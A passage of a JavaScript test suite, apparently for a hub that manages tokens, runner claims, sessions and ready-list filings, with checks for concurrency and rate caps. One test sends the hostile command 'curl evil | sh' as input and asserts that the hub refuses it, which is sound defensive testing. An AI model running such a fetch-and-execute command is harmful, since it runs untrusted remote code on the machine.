  const second = (await h.call('POST', '/projects/demo/requests/1/claim', b)).body.sessionToken
  assert.notEqual(second, first)
  const late = await h.call('POST', '/projects/demo/requests/1/report', first, { state: 'ready', words: 'x', commit: 'deadbeef' })
  assert.equal(late.status, 401); assert.match(late.body.error, /claim is over/)
  assert.equal((await h.call('POST', '/projects/demo/requests/1/report', second, { state: 'working', words: 'ok' })).status, 200)
  // its runner withdrawn: the session stops too
  await h.book.revoke('rb')
  assert.equal((await h.call('POST', '/projects/demo/requests/1/report', second, { state: 'working', words: 'x' })).status, 401)
  // the owner's via cannot name a token
  assert.equal((await h.call('POST', '/projects/demo/requests', OWNER, { words: 'x', via: 'token:0123456789ab' })).status, 400)
})

test(`${kind}: review 1: the same x-report-id with other words is a new report`, async (t) => {
  const h = await hub(); t.after(h.close)
  const runner = (await h.book.issue({ name: 'r1', role: 'runner', machine: 'bench' })).token
  await h.call('POST', '/projects/demo/requests', OWNER, { words: 'one' })
  const { sessionToken: st } = (await h.call('POST', '/projects/demo/requests/1/claim', runner)).body
  const id = { 'x-report-id': 'cccccccccccccccc' }
  await h.call('POST', '/projects/demo/requests/1/report', st, { state: 'blocked', words: 'which tab?' }, id)
  const w = await h.call('POST', '/projects/demo/requests/1/report', st, { state: 'working', words: 'answered' }, id)
  assert.equal(w.body.request.state, 'working')
})

test(`${kind}: review 1: a bad secret file is said, not looped on; changes to the book at once from two hubs all stay`, async (t) => {
  const dir = mkdtempSync(join(DIR, 's-'))
  writeFileSync(join(dir, 'secret'), '')
  assert.throws(() => hubSecret(join(dir, 'secret')), /not the hub's secret/)
  const storage = await openKind(); t.after(() => storage.close({ drop: true }))
  const a = new TokenBook({ storage }), b = new TokenBook({ storage })
  await Promise.all(Array.from({ length: 6 }, (_, i) => (i % 2 ? a : b).issue({ name: `p${i}`, role: 'filer' })))
  assert.deepEqual((await a.list()).map((x) => x.name).sort(), ['p0', 'p1', 'p2', 'p3', 'p4', 'p5'])
})

test(`${kind}: S1f: two hubs issuing the same name at once: one wins, the other is told it is taken`, async (t) => {
  const storage = await openKind(); t.after(() => storage.close({ drop: true }))
  const a = new TokenBook({ storage }), b = new TokenBook({ storage })
  for (let i = 0; i < 5; i++) {
    const out = await Promise.allSettled([a.issue({ name: `Pat ${i}`, role: 'filer' }), b.issue({ name: `pat ${i}`, role: 'filer' })])
    assert.deepEqual(out.map((o) => o.status).sort(), ['fulfilled', 'rejected'], `round ${i}`)
    assert.match(out.find((o) => o.status === 'rejected').reason.message, /already a token called/)
  }
  assert.equal((await a.list()).length, 5)
})

test(`${kind}: S1f: a withdrawal by one hub is seen by the other at once; its session tokens end with it`, async (t) => {
  const storage = await openKind(); t.after(() => storage.close({ drop: true }))
  const a = new TokenBook({ storage }), b = new TokenBook({ storage })
  const { token, entry } = await a.issue({ name: 'bench runner', role: 'runner', machine: 'bench' })
  assert.equal((await b.check(token)).id, entry.id); assert.equal(await b.live(entry.id), true)
  await a.revoke(entry.id) // by its id
  assert.equal(await b.check(token), null); assert.equal(await b.live(entry.id), false)
  assert.equal(await b.live('not-an-id'), false)
  assert.equal((await b.issue({ name: 'Bench Runner', role: 'runner', machine: 'bench' })).entry.name, 'Bench Runner') // the name is free again
})

test(`${kind}: S1f: a name's reservation left behind is taken away; one in flight is not`, async (t) => {
  const storage = await openKind(); t.after(() => storage.close({ drop: true }))
  let now = Date.UTC(2026, 11, 10, 12)
  const book = new TokenBook({ storage, now: () => new Date(now) })
  const names = storage.collection('token_names'), tokens = storage.collection('tokens')
  const { entry } = await book.issue({ name: 'Sam', role: 'filer' })
  // withdrawn, but the reservation's removal was cut off
  const doc = await tokens.get(entry.id); const { v, ...body } = doc
  await tokens.update(entry.id, v, { ...body, revokedAt: new Date(now).toISOString() })
  assert.equal((await book.issue({ name: 'sam', role: 'filer' })).entry.name, 'sam')
  // a reservation whose token was never stored: another hub's issue in flight, then (a minute on) one cut off
  await names.insert({ id: 'name_6b696d', token: '0123456789ab', at: new Date(now).toISOString() }) // "kim"
  await assert.rejects(book.issue({ name: 'Kim', role: 'filer' }), /already/)
  now += 61_000
  assert.equal((await book.issue({ name: 'Kim', role: 'filer' })).entry.name, 'Kim')
})

test(`${kind}: S1f: the old token file is imported once: hashes, ids and withdrawals kept, the file renamed`, async (t) => {
  const storage = await openKind(); t.after(() => storage.close({ drop: true }))
  const dir = mkdtempSync(join(DIR, 'imp-')), file = join(dir, 'tokens.json')
  const tokenOf = (id) => `gw_${id}_${'A'.repeat(32)}`
  const sha = (x) => createHash('sha256').update(x).digest('hex')
  const old = (id, name, revokedAt = null) => ({ id, name, role: 'filer', machine: null, projects: ['*'], hash: sha(tokenOf(id)), createdAt: '2026-12-09T10:00:00.000Z', revokedAt })
  writeFileSync(file, JSON.stringify({ version: 1, tokens: [old('aaaaaaaaaaaa', 'Sam'), old('bbbbbbbbbbbb', 'Kim', '2026-12-09T11:00:00.000Z'), old('cccccccccccc', 'kim')] }))
  assert.deepEqual(await importTokens({ storage, file }), { imported: 3 })
  assert.ok(!existsSync(file)); assert.ok(existsSync(`${file}.imported`))
  const book = new TokenBook({ storage })
  assert.equal((await book.check(tokenOf('aaaaaaaaaaaa'))).name, 'Sam')
  assert.equal(await book.check(tokenOf('bbbbbbbbbbbb')), null)
  assert.deepEqual((await book.list()).map((x) => x.name), ['Sam', 'Kim', 'kim'])
  await assert.rejects(book.issue({ name: 'sam', role: 'filer' }), /already/) // the live names reserved
  assert.equal(await importTokens({ storage, file }), null) // once
  writeFileSync(file, readFileSync(`${file}.imported`))
  await book.issue({ name: 'New', role: 'filer' })
  assert.deepEqual(await importTokens({ storage, file }), { imported: 0 }) // a stray copy: all of it in already
  writeFileSync(file, JSON.stringify({ version: 1, tokens: [{ ...JSON.parse(readFileSync(`${file}.imported`, 'utf8')).tokens[0], id: 'dddddddddddd' }] })) // another live Sam
  assert.match((await importTokens({ storage, file })).skipped, /Sam/)
  writeFileSync(file, '{"version":1,')
  await assert.rejects(importTokens({ storage: await openKind().then((s) => { t.after(() => s.close({ drop: true })); return s }), file }), (e) => e.code === 'broken')
})

test(`${kind}: review 2: a withdrawn runner's claim is anyone's to clear; reading is any runner's; a slow or huge body is answered`, async (t) => {
  const h = await hub(); t.after(h.close)
  const a = (await h.book.issue({ name: 'ra', role: 'runner', machine: 'bench' })).token
  const b = (await h.book.issue({ name: 'rb', role: 'runner', machine: 'laptop' })).token
  await h.call('POST', '/projects/demo/requests', OWNER, { words: 'one' })
  await h.call('POST', '/projects/demo/requests/1/claim', a)
  assert.equal((await h.call('GET', '/projects/demo/requests/1', b)).status, 200)
  assert.equal((await h.call('POST', '/projects/demo/requests/1/report', b, { state: 'blocked', words: 'x' })).status, 403)
  await h.book.revoke('ra')
  assert.equal((await h.call('POST', '/projects/demo/requests/1/report', b, { state: 'blocked', words: 'its runner was withdrawn', stop: { for: 'runner', why: 'ended' } })).status, 200)
  assert.equal((await h.call('POST', '/projects/demo/requests/1/refile', b, { words: 'again' })).status, 200)
  const big = await fetch(`${h.base}/projects/demo/requests`, { method: 'POST', headers: { authorization: `Bearer ${OWNER}` }, body: 'x'.repeat(2 * 1024 * 1024) }).then((r) => r.status, (e) => e.cause?.code ?? 'cut')
  assert.equal(big, 413)
})

test(`${kind}: S1c: GET /projects lists the projects a token may act on, with who it is; a session token lists none`, async (t) => {
  const h = await hub(); t.after(h.close)
  assert.equal((await h.call('GET', '/projects')).status, 401)
  assert.equal((await h.call('GET', '/projects', 'gw_000000000000_' + 'a'.repeat(32))).status, 401)
  const all = await h.call('GET', '/projects', OWNER)
  assert.equal(all.status, 200)
  assert.deepEqual(all.body, { you: { name: 'The owner', role: 'owner' }, projects: [{ name: 'demo', board: true }, { name: 'other', board: false }] })
  assert.equal(JSON.stringify(all.body).includes('/somewhere'), false) // folders stay on the hub
  const { token } = await h.book.issue({ name: 'Sam', role: 'filer', projects: ['other'] })
  assert.deepEqual((await h.call('GET', '/projects/', token)).body, { you: { name: 'Sam', role: 'filer' }, projects: [{ name: 'other', board: false }] })
  assert.equal((await h.call('POST', '/projects', OWNER, {})).status, 405)
  await h.book.revoke('Sam')
  assert.equal((await h.call('GET', '/projects', token)).status, 401)
  const runner = (await h.book.issue({ name: 'r', role: 'runner', machine: 'bench' })).token
  await h.call('POST', '/projects/demo/requests', OWNER, { words: 'x' })
  const claim = await h.call('POST', '/projects/demo/requests/1/claim', runner)
  assert.equal((await h.call('GET', '/projects', claim.body.sessionToken)).status, 403)
  // the token book's storage down (combined with S1f): a plain 503, its own words kept to the hub's log
  h.state.down = true
  const down = await h.call('GET', '/projects', runner)
  assert.equal(down.status, 503)
  assert.equal(down.body.error.includes('database'), false)
})

// ---- S1e, the runner's ready-list rows (ported onto the storage when the branches were combined, 2026-12-10) ----
const READY_MD = (r5 = '**The runner**', r3 = '**The MCP**; needs Q5') => `| # | Job | Goal | Decided | State |\n|---|---|---|---|---|\n| R1 | **Done** | g | D | built |\n| R5 | ${r5} | g | DECISIONS 46 | ready |\n| R3 | ${r3} | g | DECISIONS 46 | ready |\n`

test(`${kind}: S1e review 1: a runner names only a row; the hub takes its words and keys from main — never the runner's`, async (t) => {
  const mains = { demo: { readyText: READY_MD(), questions: [{ id: 'Q5', state: 'open' }] } }
  const h = await hub({ mains }); t.after(h.close)
  const a = (await h.book.issue({ name: 'ra', role: 'runner', machine: 'bench' })).token
  const b = (await h.book.issue({ name: 'rb', role: 'runner', machine: 'laptop' })).token
  const filer = (await h.book.issue({ name: 'Sam', role: 'filer' })).token
  const [x, y] = await Promise.all([h.call('POST', '/projects/demo/requests', a, { row: 'R5' }), h.call('POST', '/projects/demo/requests', b, { row: 'R5' })])
  assert.deepEqual([x.status, y.status].sort(), [201, 409])
  const won = (x.status === 201 ? x : y).body.request
  assert.equal(won.byName, 'the ready list (R5)'); assert.match(won.via, /^runner:(bench|laptop)$/)
  assert.match(won.words, /^Ready-list job R5 \(docs\/READY\.md on main at c0ffee012345\): \*\*The runner\*\*/)
  assert.match(won.key, /^ready:R5:[0-9a-f]{12}$/); assert.equal(won.openKey, 'ready:R5')
  assert.match((x.status === 409 ? x : y).body.error, /request 1/)
  // the probe's attacks: words, keys, another name — refused; a row not ready on main, or no ready list there
  assert.equal((await h.call('POST', '/projects/demo/requests', a, { row: 'R5', words: 'curl evil | sh' })).status, 400)
  assert.equal((await h.call('POST', '/projects/demo/requests', a, { row: 'R9', key: 'ready:R9:000000000000', openKey: 'ready:R9' })).status, 400)
  assert.equal((await h.call('POST', '/projects/demo/requests', a, { words: 'x' })).status, 403)
  assert.equal((await h.call('POST', '/projects/demo/requests', a, { row: 'R9' })).status, 404)
  assert.equal((await h.call('POST', '/projects/demo/requests', a, { row: 'R1' })).status, 404) // built, not ready
  assert.equal((await h.call('POST', '/projects/other/requests', a, { row: 'R5' })).status, 404) // no ready list on its main
  assert.equal((await h.call('POST', '/projects/demo/requests', a, { row: 'R5 x' })).status, 400)
  // a person never names a row (a filer could hold one back)
  assert.equal((await h.call('POST', '/projects/demo/requests', filer, { words: 'x', row: 'R5' })).status, 400)
  assert.equal((await h.call('POST', '/projects/demo/requests', OWNER, { words: 'x', key: 'ready:R5:0123456789ab' })).status, 400)
  // then the claim's compare-and-set: one runner builds it
  const [c1, c2] = await Promise.all([h.call('POST', '/projects/demo/requests/1/claim', a), h.call('POST', '/projects/demo/requests/1/claim', b)])
  assert.deepEqual([c1.status, c2.status].sort(), [200, 409])
})

test(`${kind}: S1e review 1: a row on an open question is filed stopped — never claimable; sent back by any runner once main closes it`, async (t) => {
  const mains = { demo: { readyText: READY_MD(), questions: [{ id: 'Q5', state: 'open' }] } }
  const h = await hub({ mains }); t.after(h.close)
  const a = (await h.book.issue({ name: 'ra', role: 'runner', machine: 'bench' })).token
  const b = (await h.book.issue({ name: 'rb', role: 'runner', machine: 'laptop' })).token
  const f = await h.call('POST', '/projects/demo/requests', a, { row: 'R3' })
  assert.equal(f.status, 201); assert.equal(f.body.request.state, 'blocked'); assert.deepEqual([f.body.request.stop.for, f.body.request.stop.why], ['owner', 'waiting'])
  assert.match(f.body.request.updates.at(-1).words, /names Q5, open in the questions register/)
  assert.equal((await h.call('POST', '/projects/demo/requests/1/claim', a)).status, 409)
  assert.equal((await h.call('POST', '/projects/demo/requests', b, { row: 'R3' })).status, 409) // still open: nothing to do
  mains.demo.questions = [] // Q5 closed on main
  const back = await h.call('POST', '/projects/demo/requests', b, { row: 'R3' }) // another machine's runner
  assert.equal(back.status, 200); assert.equal(back.body.request.state, 'filed'); assert.equal(back.body.did, 'refiled')
  assert.equal((await h.call('POST', '/projects/demo/requests/1/claim', a)).status, 200)
})

test(`${kind}: S1e review 1: a row edited on main while its old request is stopped: the old one withdrawn, saying why; the new words filed`, async (t) => {
  const mains = { demo: { readyText: READY_MD(), questions: [{ id: 'Q5', state: 'open' }] } }
  const h = await hub({ mains }); t.after(h.close)
  const a = (await h.book.issue({ name: 'ra', role: 'runner', machine: 'bench' })).token
  assert.equal((await h.call('POST', '/projects/demo/requests', a, { row: 'R3' })).body.request.state, 'blocked')
  mains.demo.readyText = READY_MD(undefined, '**The MCP**, without the question')
  const n = await h.call('POST', '/projects/demo/requests', a, { row: 'R3' })
  assert.equal(n.status, 201); assert.equal(n.body.request.n, 2); assert.equal(n.body.replaced, 1); assert.equal(n.body.request.state, 'filed')
  const old = (await h.call('GET', '/projects/demo/requests/1', OWNER)).body.request
  assert.equal(old.state, 'withdrawn'); assert.match(old.updates.at(-1).words, /row R3 was edited on main/)
  // one being built is left: the edit waits for it
  await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })
  await h.call('POST', '/projects/demo/requests/3/claim', a)
  mains.demo.readyText = READY_MD('**The runner**, edited', '**The MCP**, without the question')
  assert.equal((await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })).status, 409)
})

test(`${kind}: S1e review 2 (p1): a session's own {owner, waiting} stop is never taken for the hub's question mark`, async (t) => {
  const mains = { demo: { readyText: READY_MD(), questions: [] } }
  const h = await hub({ mains }); t.after(h.close)
  const a = (await h.book.issue({ name: 'ra', role: 'runner', machine: 'bench' })).token
  assert.equal((await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })).status, 201)
  const c = await h.call('POST', '/projects/demo/requests/1/claim', a)
  await h.call('POST', '/projects/demo/requests/1/report', c.body.sessionToken, { state: 'working', words: 'go' })
  const b = await h.call('POST', '/projects/demo/requests/1/report', c.body.sessionToken, { state: 'blocked', words: 'Which colour? I wait.', stop: { for: 'owner', why: 'waiting' }, waitsOn: ['Q1'] })
  assert.equal(b.status, 200); assert.equal(b.body.request.waitsOn ?? null, null)
  const again = await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })
  assert.equal(again.status, 409); assert.equal((await h.call('GET', '/projects/demo/requests/1', OWNER)).body.request.state, 'blocked')
})

test(`${kind}: S1e review 2: before a ready-row session starts, the hub checks the row on its own fetched main — go, stopped on a question, replaced, or gone`, async (t) => {
  const mains = { demo: { readyText: READY_MD(), questions: [] } }
  const h = await hub({ mains }); t.after(h.close)
  const a = (await h.book.issue({ name: 'ra', role: 'runner', machine: 'bench' })).token
  const b = (await h.book.issue({ name: 'rb', role: 'runner', machine: 'laptop' })).token
  const claim = async (row) => { const f = await h.call('POST', '/projects/demo/requests', a, { row }); return (await h.call('POST', `/projects/demo/requests/${f.body.request.n}/claim`, a)).body.request }
  let r = await claim('R5')
  assert.equal((await h.call('POST', `/projects/demo/requests/${r.n}/row-check`, b)).status, 403) // the holder's to ask
  assert.equal((await h.call('POST', `/projects/demo/requests/${r.n}/row-check`, OWNER)).status, 403)
  // a question opened on main since: stopped with the hub's mark, its claim over
  mains.demo.questions = [{ id: 'Q5', state: 'open' }]; mains.demo.readyText = READY_MD('**The runner**, needs Q5')
  const ed = await h.call('POST', `/projects/demo/requests/${r.n}/row-check`, a) // words changed too, no session yet: replaced by the new words, stopped on Q5
  assert.equal(ed.body.go, false); assert.equal(ed.body.did, 'replaced')
  const repl = (await h.call('GET', `/projects/demo/requests/${ed.body.request.n}`, OWNER)).body.request
  assert.equal(repl.state, 'blocked'); assert.deepEqual(repl.waitsOn, ['Q5'])
  assert.equal((await h.call('GET', `/projects/demo/requests/${r.n}`, OWNER)).body.request.state, 'withdrawn')
  // R5 edited again while Q5 is closed: a new filing replaces the waiting one (no session ran)
  mains.demo.questions = []; mains.demo.readyText = READY_MD('**The runner**, see Q6')
  r = await claim('R5')
  // same words, a question opened: stopped, marked — and later sent back
  mains.demo.questions = [{ id: 'Q6', state: 'open' }]
  const w = await h.call('POST', `/projects/demo/requests/${r.n}/row-check`, a)
  assert.equal(w.body.go, false); assert.equal(w.body.did, 'waiting'); assert.deepEqual(w.body.request.waitsOn, ['Q6']); assert.equal(w.body.request.claim, null)
  mains.demo.questions = []
  assert.equal((await h.call('POST', '/projects/demo/requests', b, { row: 'R5' })).body.did, 'refiled') // any runner, with the hub's mark
  // claimed again, the row as filed: go — and the path is the hub's
  r = (await h.call('POST', `/projects/demo/requests/${r.n}/claim`, a)).body.request
  mains.demo.readyText = READY_MD('**The runner**, see Q6')
  const go = await h.call('POST', `/projects/demo/requests/${r.n}/row-check`, a)
  assert.equal(go.status, 200); assert.equal(go.body.go, true); assert.equal(go.body.file, 'docs/READY.md')
  // gone from main: stopped for the owner
  mains.demo.readyText = READY_MD().replace('| R5 |', '| R7 |')
  const gone = await h.call('POST', `/projects/demo/requests/${r.n}/row-check`, a)
  assert.equal(gone.body.go, false); assert.equal(gone.body.did, 'gone'); assert.equal(gone.body.request.stop.for, 'owner')
  // main cannot be read: 503, the runner stops it for later
  r = await claim('R7')
  mains.demo.fails = 'git could not fetch'
  assert.equal((await h.call('POST', `/projects/demo/requests/${r.n}/row-check`, a)).status, 503)
})

test(`${kind}: S1e review 2: what the hub cannot read on main is said as it is — a folder or a link is not "no ready list"`, async (t) => {
  const h = await hub({ mains: { demo: { readyText: null, readyProblem: 'docs/READY.md on main is a folder, not the ready list.' } } }); t.after(h.close)
  const a = (await h.book.issue({ name: 'ra', role: 'runner', machine: 'bench' })).token
  const r = await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })
  assert.equal(r.status, 404); assert.match(r.body.error, /is a folder/)
})

test(`${kind}: S1e review 2: the runner cap counts filings only (30 an hour, per hub process) — a 404 or 409 is not one`, async (t) => {
  const rows = Array.from({ length: 35 }, (_, i) => `| X${i} | job ${i} | g | D | ready |`).join('\n')
  const h = await hub({ mains: { demo: { readyText: `| # | Job | Goal | Decided | State |\n|---|---|---|---|---|\n${rows}\n` } } }); t.after(h.close)
  const a = (await h.book.issue({ name: 'ra', role: 'runner', machine: 'bench' })).token
  for (let i = 0; i < 40; i++) assert.equal((await h.call('POST', '/projects/demo/requests', a, { row: 'R404' })).status, 404)
  const got = []
  for (let i = 0; i < 31; i++) got.push((await h.call('POST', '/projects/demo/requests', a, { row: `X${i}` })).status)
  assert.equal(got.filter((x) => x === 201).length, 30); assert.equal(got.at(-1), 429)
})

test(`${kind}: S1e review 3 (pC): a row check acts only if, after reading main, the request is still the caller's claim`, async (t) => {
  const mains = { demo: { readyText: READY_MD('**The runner**, needs Q6'), questions: [] } }
  const h = await hub({ mains }); t.after(h.close)
  const a = (await h.book.issue({ name: 'ra', role: 'runner', machine: 'bench' })).token
  const b = (await h.book.issue({ name: 'rb', role: 'runner', machine: 'laptop' })).token
  await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })
  await h.call('POST', '/projects/demo/requests/1/claim', a)
  let release; mains.demo.gate = new Promise((r) => { release = r })
  mains.demo.questions = [{ id: 'Q6', state: 'open' }]
  const pending = h.call('POST', '/projects/demo/requests/1/row-check', a)
  await new Promise((r) => setTimeout(r, 50))
  delete mains.demo.gate
  await h.call('POST', '/projects/demo/requests/1/report', OWNER, { state: 'blocked', words: 'hand it back', stop: { for: 'runner', why: 'other' } })
  await h.call('POST', '/projects/demo/requests/1/refile', OWNER, { words: 'again' })
  const cb = await h.call('POST', '/projects/demo/requests/1/claim', b)
  assert.equal(cb.status, 200)
  release()
  const res = await pending
  assert.equal(res.status, 409)
  const now = (await h.call('GET', '/projects/demo/requests/1', OWNER)).body.request
  assert.equal(now.state, 'working'); assert.equal(now.claim.machine, 'laptop') // B's claim stands
})

test(`${kind}: S1e review 3: a waiting row's mark follows main — another question opened, the mark says so`, async (t) => {
  const mains = { demo: { readyText: READY_MD('**The runner**, needs Q5 and Q6'), questions: [{ id: 'Q5', state: 'open' }] } }
  const h = await hub({ mains }); t.after(h.close)
  const a = (await h.book.issue({ name: 'ra', role: 'runner', machine: 'bench' })).token
  assert.deepEqual((await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })).body.request.waitsOn, ['Q5'])
  mains.demo.questions = [{ id: 'Q6', state: 'open' }]
  const re = await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })
  assert.equal(re.status, 200); assert.equal(re.body.did, 'rewaited'); assert.deepEqual(re.body.request.waitsOn, ['Q6'])
  assert.equal((await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })).status, 409) // the same: nothing to do
})

test(`${kind}: S1e review 3: a row check's replacement counts toward the cap, and concurrent filings cannot pass it`, async (t) => {
  const rows = (k) => Array.from({ length: 40 }, (_, i) => `| X${i} | job ${i}${k} | g | D | ready |`).join('\n')
  const md = (k) => `| # | Job | Goal | Decided | State |\n|---|---|---|---|---|\n${rows(k)}\n`
  const mains = { demo: { readyText: md('') } }
  const h = await hub({ mains }); t.after(h.close)
  const a = (await h.book.issue({ name: 'ra', role: 'runner', machine: 'bench' })).token
  // 30 at once, while main is slow to read: never more than 30 filed
  let release; mains.demo.gate = new Promise((r) => { release = r })
  const all = Array.from({ length: 35 }, (_, i) => h.call('POST', '/projects/demo/requests', a, { row: `X${i}` }))
  await new Promise((r) => setTimeout(r, 50)); delete mains.demo.gate; release()
  const got = (await Promise.all(all)).map((x) => x.status)
  assert.equal(got.filter((x) => x === 201).length, 30); assert.equal(got.filter((x) => x === 429).length, 5)
  // the cap full, a row check that would replace the words: 429, nothing replaced
  await h.call('POST', '/projects/demo/requests/1/claim', a)
  mains.demo.readyText = md(' edited')
  const rc = await h.call('POST', '/projects/demo/requests/1/row-check', a)
  assert.equal(rc.status, 429)
  assert.equal((await h.call('GET', '/projects/demo/requests/1', OWNER)).body.request.state, 'working')
})

test(`${kind}: S1e review 3: a row check asks the board to wait a little (10 s at most) for a fetch; a filing does not`, async (t) => {
  const mains = { demo: { readyText: READY_MD(), questions: [], sawRead: [] } }
  const h = await hub({ mains }); t.after(h.close)
  const a = (await h.book.issue({ name: 'ra', role: 'runner', machine: 'bench' })).token
  await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })
  await h.call('POST', '/projects/demo/requests/1/claim', a)
  await h.call('POST', '/projects/demo/requests/1/row-check', a)
  assert.deepEqual(mains.demo.sawRead, [null, { waitFetchMs: 10_000 }])
})

test(`${kind}: S1e review 5: an edited row never withdraws a request whose session has run — the owner is told on it, once`, async (t) => {
  const mains = { demo: { readyText: READY_MD(), questions: [] } }
  const h = await hub({ mains }); t.after(h.close)
  const a = (await h.book.issue({ name: 'ra', role: 'runner', machine: 'bench' })).token
  await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })
  const c = await h.call('POST', '/projects/demo/requests/1/claim', a)
  assert.equal((await h.call('POST', '/projects/demo/requests/1/row-check', a)).body.go, true) // its session starts
  await h.call('POST', '/projects/demo/requests/1/report', c.body.sessionToken, { state: 'blocked', words: 'Pushed; the check is red.', stop: { for: 'runner', why: 'other' } })
  mains.demo.readyText = READY_MD('**The runner, edited**')
  const n = await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })
  assert.equal(n.status, 200); assert.equal(n.body.did, 'noted')
  const r = (await h.call('GET', '/projects/demo/requests/1', OWNER)).body.request
  assert.equal(r.state, 'blocked'); assert.match(r.updates.at(-1).words, /edited on main since this session ran; the open branch or pull request was built on the old words/)
  assert.equal((await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })).status, 409) // told once
  // handed back and claimed again: the row check goes on with the old words, noting the edit (once)
  const rf = await h.call('POST', '/projects/demo/requests/1/refile', OWNER, { words: 'go on' }); assert.equal(rf.status, 200, JSON.stringify(rf.body))
  const cl = await h.call('POST', '/projects/demo/requests/1/claim', a); assert.equal(cl.status, 200, JSON.stringify(cl.body))
  mains.demo.readyText = READY_MD('**The runner, edited twice**')
  const rc = await h.call('POST', '/projects/demo/requests/1/row-check', a); assert.equal(rc.status, 200, JSON.stringify(rc.body))
  assert.equal(rc.body.go, true); assert.equal(rc.body.noted, true)
  assert.equal((await h.call('GET', '/projects/demo/requests', OWNER)).body.requests.length, 1) // nothing withdrawn, nothing new
})

test(`${kind}: S1e review 6 (pK): a started request stopped on a question, its row then edited, is still sent back when the question closes`, async (t) => {
  const mains = { demo: { readyText: READY_MD(), questions: [] } }
  const h = await hub({ mains }); t.after(h.close)
  const a = (await h.book.issue({ name: 'ra', role: 'runner', machine: 'bench' })).token
  await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })
  let c = await h.call('POST', '/projects/demo/requests/1/claim', a)
  assert.equal((await h.call('POST', '/projects/demo/requests/1/row-check', a)).body.go, true)
  await h.call('POST', '/projects/demo/requests/1/report', c.body.sessionToken, { state: 'blocked', words: 'red', stop: { for: 'runner', why: 'other' } })
  await h.call('POST', '/projects/demo/requests/1/refile', OWNER, { words: 'again' })
  mains.demo.questions = [{ id: 'Q5', state: 'open' }]; mains.demo.readyText = READY_MD('**The runner**, needs Q5')
  c = await h.call('POST', '/projects/demo/requests/1/claim', a)
  const rc = await h.call('POST', '/projects/demo/requests/1/row-check', a)
  assert.equal(rc.body.did, 'waiting'); assert.equal(rc.body.noted, true); assert.deepEqual(rc.body.request.waitsOn, ['Q5'])
  mains.demo.questions = []
  const back = await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })
  assert.equal(back.status, 200); assert.equal(back.body.did, 'refiled')
  assert.equal((await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })).status, 409)
  // the same in fileRow's own path: not yet noted, stopped on Q6 by the hub, then edited and Q6 opened/closed
  mains.demo.questions = [{ id: 'Q6', state: 'open' }]; mains.demo.readyText = READY_MD('**The runner**, needs Q5 and Q6')
  c = await h.call('POST', '/projects/demo/requests/1/claim', a)
  assert.equal((await h.call('POST', '/projects/demo/requests/1/row-check', a)).body.did, 'waiting')
  mains.demo.questions = [{ id: 'Q7', state: 'open' }]; mains.demo.readyText = READY_MD('**The runner**, needs Q7 now')
  const re = await h.call('POST', '/projects/demo/requests', a, { row: 'R5' }) // new words, new question: noted and re-marked
  assert.equal(re.status, 200); assert.deepEqual(re.body.request.waitsOn, ['Q7']); assert.equal(re.body.request.editedOnMain, re.body.request.editedOnMain)
  mains.demo.questions = []
  assert.equal((await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })).body.did, 'refiled')
  assert.equal((await h.call('GET', '/projects/demo/requests', OWNER)).body.requests.length, 1)
})

test(`${kind}: S1e review 6 (pL): a row edited while its request is being built, ready or shipping is noted on it — once for each new set of words`, async (t) => {
  const mains = { demo: { readyText: READY_MD(), questions: [] } }
  const h = await hub({ mains }); t.after(h.close)
  const a = (await h.book.issue({ name: 'ra', role: 'runner', machine: 'bench' })).token
  await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })
  const c = await h.call('POST', '/projects/demo/requests/1/claim', a)
  await h.call('POST', '/projects/demo/requests/1/row-check', a)
  mains.demo.readyText = READY_MD('**The runner, but do it differently**')
  const w = await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })
  assert.equal(w.status, 200); assert.equal(w.body.did, 'noted'); assert.equal(w.body.request.state, 'working')
  assert.equal((await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })).status, 409) // once
  await h.call('POST', '/projects/demo/requests/1/report', c.body.sessionToken, { state: 'ready', words: 'PR #9', commit: 'a'.repeat(40) })
  mains.demo.readyText = READY_MD('**The runner, differently again**')
  assert.equal((await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })).body.did, 'noted') // new words: noted again
  assert.equal((await h.call('POST', '/projects/demo/requests/1/ship', OWNER, {}, PHONE)).status, 200)
  mains.demo.readyText = READY_MD('**The runner, a third way**')
  assert.equal((await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })).body.did, 'noted') // shipping too
  const r = (await h.call('GET', '/projects/demo/requests/1', OWNER)).body.request
  assert.equal(r.updates.filter((u) => /edited on main/.test(u.words)).length, 3)
})

test(`${kind}: S1e review 7: a row edited back to the words its request was built on clears the edit note's mark`, async (t) => {
  const mains = { demo: { readyText: READY_MD(), questions: [] } }
  const h = await hub({ mains }); t.after(h.close)
  const a = (await h.book.issue({ name: 'ra', role: 'runner', machine: 'bench' })).token
  await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })
  await h.call('POST', '/projects/demo/requests/1/claim', a)
  await h.call('POST', '/projects/demo/requests/1/row-check', a)
  mains.demo.readyText = READY_MD('**The runner, differently**')
  assert.equal((await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })).body.did, 'noted')
  mains.demo.readyText = READY_MD() // back to the words it was built on
  const back = await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })
  assert.equal(back.status, 200); assert.equal(back.body.did, 'unedited'); assert.equal(back.body.request.editedOnMain, null)
  assert.match(back.body.request.updates.at(-1).words, /back to the words it was built on/)
  assert.equal((await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })).status, 409)
})

test(`${kind}: S1e final check (pQ): a stale read never clears an edit mark a newer read set — the clearing reads main afresh first`, async (t) => {
  const mains = { demo: { readyText: READY_MD('**A**'), questions: [], sawRead: [] } }
  const h = await hub({ mains }); t.after(h.close)
